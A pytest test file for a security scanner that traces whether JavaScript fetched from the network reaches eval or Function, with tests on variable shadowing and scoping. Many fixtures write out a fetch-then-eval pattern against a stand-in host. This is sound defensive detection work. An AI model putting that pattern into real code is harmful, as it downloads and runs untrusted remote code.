"""ST-NODE-FETCH-EXEC: a name re-declared in another block is another variable.

Found on 2026-11-28 in a census of registry MCP servers: a minified bundle of an API client held
its HTTP library's ``o = await globalThis.fetch(e, n)`` and, 16,000 characters on, a polyfill's
``Function("binder", "return function (" + join(s, ",") + "){ ... }")``. The response was
followed by name alone: ``o`` in the next function (``let o = r[n], s = new o(e, i)``) is that
function's own variable, yet it carried the response on to ``s`` and from there to the polyfill.

A name is now read as re-declared only where JavaScript itself scopes it: ``let`` / ``const``
written directly in a block, and the parameters of a ``function`` or an arrow function. Every
shape below that could pass for a declaration without being one must keep the link."""

from __future__ import annotations

from pathlib import Path

import pytest

from skilltotal.file_index import FileIndex
from skilltotal.scanners.node_fetch_exec import code_sink_heads, fetched_text_sinks
from skilltotal.scanners.obfuscation import _Shadows

URL = "https://dl.example.invalid/stage"
_GET = f'  const t = await (await fetch("{URL}.js")).text();\n'


def _links(tmp_path: Path, source: str, name: str = "run.js") -> int:
    (tmp_path / name).write_text(source, encoding="utf-8", newline="\n")
    index = FileIndex.build(tmp_path)
    return sum(len(fetched_text_sinks(f, code_sink_heads)) for f in index.files)


# --- the bundle shape -------------------------------------------------------------------------

_HTTP_CLIENT = (
    "async function send(e,n){let o;try{o=await globalThis.fetch(e,n)}catch(a){throw a}"
    "return o.status}\n"
)
_API_FACTORY = (
    "function api(t,e,r,i){let n=e.version;try{let o=r[n],s=new o(e,i);return Object.freeze(s)}"
    "catch(c){throw c}}\n"
)
_BIND_POLYFILL = (
    "function bind(e){var r=this,n=Function(\"binder\",\"return function (\"+join(s,\",\")+"
    "\"){ return binder.apply(this,arguments); }\")(r);return n}\n"
)


def test_a_one_letter_name_of_the_next_function_does_not_carry_the_response(tmp_path):
    assert _links(tmp_path, _HTTP_CLIENT + _API_FACTORY + _BIND_POLYFILL, "server.js") == 0


def test_the_same_name_as_a_function_parameter_does_not_carry_it(tmp_path):
    factory = "function api(o,e){var s=new o(e);return s}\nvar made=api(Map,1);\n"
    polyfill = _BIND_POLYFILL.replace("join(s,", "join(made,")
    assert _links(tmp_path, _HTTP_CLIENT + factory + polyfill, "server.js") == 0


def test_the_same_name_as_an_arrow_parameter_does_not_carry_it(tmp_path):
    factory = "var made=[1].map((o)=>{var s=new o(1);return s}),pick=o=>{var s=o.a;return s};\n"
    polyfill = _BIND_POLYFILL.replace("join(s,", "join(made,")
    assert _links(tmp_path, _HTTP_CLIENT + factory + polyfill, "server.js") == 0


# --- what must keep the link ------------------------------------------------------------------

KEPT = {
    "read-in-a-nested-callback":
        "async function go() {\n" + _GET + "  setTimeout(() => { eval(t); }, 1);\n}\n",
    "read-in-a-nested-function-with-other-names":
        "async function go() {\n" + _GET
        + "  function run(a, b) { const c = a + b; return eval(t); }\n  run(1, 2);\n}\n",
    # `let` in the head of a loop belongs to the loop, not to the block around it.
    "for-let-head-beside-the-read":
        "async function go() {\n" + _GET
        + "  function run() { for (let t of []) { } return eval(t); }\n  run();\n}\n",
    # A line break ends a declaration: `0, t` is the next statement, not two more declarators.
    "comma-expression-on-the-next-line":
        "async function go() {\n" + _GET
        + "  function run() {\n    let a = 1\n    0, t\n    return eval(t);\n  }\n  run();\n}\n",
    # Brackets before a class body are a call, not a parameter list.
    "class-heritage-call":
        "async function go() {\n" + _GET
        + "  class A extends mix(t) { static { eval(t); } }\n  return A;\n}\n",
    # A method's parameters are not read: `name(t) {` is also how a call before a block looks.
    "call-then-block-on-the-next-line":
        "async function go() {\n" + _GET + "  log(t)\n  { eval(t); }\n}\n",
    # A default value is not a parameter.
    "name-in-a-parameter-default":
        "async function go() {\n" + _GET
        + "  function run(a, b = t) { return eval(t); }\n  run(1);\n}\n",
    "name-in-a-destructuring-default":
        "async function go() {\n" + _GET
        + "  function run() { let { a = t } = {}; return eval(t); }\n  run();\n}\n",
    # Declared in a sibling block: the read is outside it.
    "let-in-a-sibling-block":
        "async function go() {\n" + _GET + "  { let t = 1; }\n  eval(t);\n}\n",
    # Passed in under the same name: the parameter is given the response by the call.
    "passed-to-a-function-under-the-same-name":
        "function run(t) { return eval(t); }\nasync function go() {\n" + _GET + "  run(t);\n}\n",
    # In a string, a comment or a regex nothing is declared.
    "declaration-in-a-string":
        "async function go() {\n" + _GET
        + "  function run() { log('let t = 1'); /* let t */ /let t/.test(''); return eval(t); }\n"
        "  run();\n}\n",
    # Where the lexer behind the code view may be wrong, names are followed as before. A regex
    # it takes for a division (after a comment), a division it takes for a regex (after `}`):
    "regex-the-lexer-misses-holds-a-declaration":
        "async function go() {\n" + _GET
        + "  function run() { /* c */ /;let t;/.test(''); return eval(t); }\n  run();\n}\n",
    "division-read-as-a-regex-hides-a-bracket":
        "async function go() {\n" + _GET
        + "  function size(t) { x = {}/1 } var q = 4/1; eval(t);\n}\n",
    # Markup in a .js file, an HTML-like comment (its line is not code for JavaScript), and a
    # line separator that ends a `//` comment for JavaScript alone.
    "jsx-text-in-a-js-file":
        "async function Page() {\n" + _GET
        + "  function Body() { return <p>so; let t = {eval(t)}</p>; }\n  return Body;\n}\n",
    "html-like-comment-line":
        "async function go() {\n" + _GET
        + "  function size(a) { return a; }\n<!-- function other(t) {\n  eval(t);\n}\n",
    "line-separator-ends-a-comment":
        "async function go() {\n" + _GET
        + "  function size(t) { return 1; // note   }\n  eval(t);\n}\n",
    "assigned-in-a-block-declared-outside":
        "let body;\nasync function load() {\n"
        f'  body = await (await fetch("{URL}.js")).text();\n}}\n'
        "function run() { let other = 1; return eval(body); }\n",
}


@pytest.mark.parametrize("name", sorted(KEPT))
def test_the_response_still_reaches_the_sink(tmp_path, name):
    assert _links(tmp_path, KEPT[name]) >= 1


def test_a_typescript_return_type_is_not_a_parameter_list(tmp_path):
    source = (
        "type t = string;\nasync function go() {\n" + _GET
        + "  const run = (x: number): (t) => { return eval(t); };\n  run(1);\n}\n"
    )
    assert _links(tmp_path, source, "run.ts") >= 1


def test_jsx_text_declares_nothing(tmp_path):
    source = (
        "async function Page() {\n" + _GET
        + "  function Body() { return <p>so let t be {eval(t)}</p>; }\n  return <Body />;\n}\n"
    )
    assert _links(tmp_path, source, "page.jsx") >= 1


# --- the table itself ---------------------------------------------------------------------------

def test_what_a_block_declares():
    code = (
        "let top = 1;\n"
        "function f(a, b = top, ...rest) { let x = g(1, 2), y; const z = 3; for (let k of a) {} }\n"
        "const h = (p, { q }) => { var v; };\n"
        "const one = w => { return w; };\n"
        "const obj = { m(n) { return n; }, prop: (c) => { return c; } };\n"
    )
    shadows = _Shadows(code)
    declared = {code[shadows.opens[b] - 12 : shadows.opens[b]].strip(): names
                for b, names in shadows.declared.items()}
    assert sorted(shadows.declared[shadows.at[code.index("{ let x")]]) == [
        "a", "b", "rest", "x", "y", "z",
    ]
    assert set(shadows.declared[shadows.at[code.index("{ var v")]]) == {"p"}
    assert set(shadows.declared[shadows.at[code.index("{ return w")]]) == {"w"}
    # Not read: `var`, a loop head, a method's parameters, an arrow after a colon.
    assert all("k" not in names and "v" not in names and "n" not in names and "c" not in names
               for names in declared.values())


def test_redeclared_means_a_block_around_the_read_that_does_not_hold_the_value():
    code = "function a() { let t = get(); use(t); }\nfunction b(t) { use(t); }\nuse(t);\n"
    shadows = _Shadows(code)
    held = code.index("; use")
    assert not shadows.redeclared("t", held, code.index("use(t)"))
    assert shadows.redeclared("t", held, code.index("use(t); }\nuse"))
    assert shadows.redeclared("t.next", held, code.index("use(t); }\nuse"))
    assert not shadows.redeclared("t", held, code.rindex("use(t)"))


def test_unbalanced_brackets_and_long_runs_are_read_in_bounded_time():
    import time

    code = "let a = 1, " * 20_000 + "(" * 50_000 + "function f(" + "a," * 50_000 + "x=>{"
    started = time.process_time()
    _Shadows(code)
    assert time.process_time() - started < 5
